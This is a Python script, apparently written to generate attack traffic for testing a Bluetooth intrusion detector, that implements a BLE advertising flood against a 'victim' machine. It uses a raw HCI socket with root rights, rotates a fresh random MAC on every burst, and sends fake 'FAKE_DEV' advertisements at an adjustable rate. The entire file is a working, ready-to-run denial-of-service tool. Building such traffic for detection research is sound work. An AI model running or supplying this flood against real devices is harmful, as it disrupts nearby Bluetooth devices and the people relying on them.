#!/usr/bin/env python3
"""
flood_attack.py  --  BLE Advertising Flood (DoS) generator.

Run on the ATTACKER PC (Linux + BlueZ). Uses a raw HCI socket to blast
non-connectable advertising PDUs, rotating a fresh random MAC every burst so
the Ubertooth capture on the victim PC shows a spike in packet rate, unique MAC
count and MAC entropy -- the flood signature your feature_extractor/models flag.

    sudo python3 flood_attack.py --duration 60 --gap-ms 20 --dev 0

Stop early with Ctrl+C; it disables advertising cleanly on exit.
"""

import argparse
import os
import random
import socket
import struct
import sys
import time

# HCI packet / opcode constants (Bluetooth Core spec, LE Controller commands)
HCI_COMMAND_PKT = 0x01
OGF_LE_CTL = 0x08
OCF_LE_SET_RANDOM_ADDRESS = 0x0005
OCF_LE_SET_ADV_PARAMETERS = 0x0006
OCF_LE_SET_ADV_DATA = 0x0008
OCF_LE_SET_ADV_ENABLE = 0x000A


def opcode(ogf, ocf):
    return ocf | (ogf << 10)


def send_cmd(sock, ogf, ocf, params=b""):
    """Send one HCI command packet down the raw socket."""
    pkt = struct.pack("<BHB", HCI_COMMAND_PKT, opcode(ogf, ocf), len(params)) + params
    sock.send(pkt)
    # brief drain so the controller processes each command
    time.sleep(0.002)


def random_static_mac():
    """6 random bytes; top two bits of the MSB set => BLE static random address."""
    b = [random.randint(0, 255) for _ in range(6)]
    b[5] |= 0xC0
    return bytes(b)  # little-endian order for HCI (LSB first)


def set_adv_params(sock):
    # min interval, max interval (0x0020 = 20ms), adv type 0x03 = ADV_NONCONN_IND,
    # own addr type 0x01 = random, peer addr type/addr = 0, channel map 0x07 (37/38/39),
    # filter policy 0x00
    params = struct.pack(
        "<HHBBB6sBB",
        0x0020, 0x0020, 0x03, 0x01, 0x00, b"\x00" * 6, 0x07, 0x00
    )
    send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_PARAMETERS, params)


def set_adv_data(sock):
    # AD structs: Flags (0x06) + Complete Local Name "FAKE_DEV"
    name = b"FAKE_DEV"
    ad = bytes([0x02, 0x01, 0x06]) + bytes([len(name) + 1, 0x09]) + name
    data = ad + b"\x00" * (31 - len(ad))
    send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_DATA, bytes([len(ad)]) + data)


def set_adv_enable(sock, on):
    send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_ENABLE, bytes([0x01 if on else 0x00]))


def main():
    ap = argparse.ArgumentParser(description="BLE advertising flood generator")
    ap.add_argument("--duration", type=int, default=60, help="seconds to flood")
    ap.add_argument("--gap-ms", type=int, default=20,
                    help="delay between bursts in ms (smaller = heavier flood)")
    ap.add_argument("--dev", type=int, default=0, help="HCI device index (hci0 -> 0)")
    args = ap.parse_args()

    if os.geteuid() != 0:
        sys.exit("Run with sudo -- raw HCI sockets need root.")

    sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_RAW, socket.BTPROTO_HCI)
    sock.bind((args.dev,))

    gap = args.gap_ms / 1000.0
    end = time.time() + args.duration
    bursts = 0

    print(f"[*] Flooding via hci{args.dev} for {args.duration}s, "
          f"~{args.gap_ms}ms/burst. Ctrl+C to stop.")
    try:
        while time.time() < end:
            mac = random_static_mac()
            set_adv_enable(sock, False)                       # must be off to set random addr
            send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_RANDOM_ADDRESS, mac)
            set_adv_params(sock)
            set_adv_data(sock)
            set_adv_enable(sock, True)
            bursts += 1
            if bursts % 50 == 0:
                print(f"    {bursts} bursts sent...")
            time.sleep(gap)
    except KeyboardInterrupt:
        print("\n[*] Interrupted.")
    finally:
        set_adv_enable(sock, False)
        sock.close()
        print(f"[*] Done. {bursts} advertising bursts emitted.")


if __name__ == "__main__":
    main()
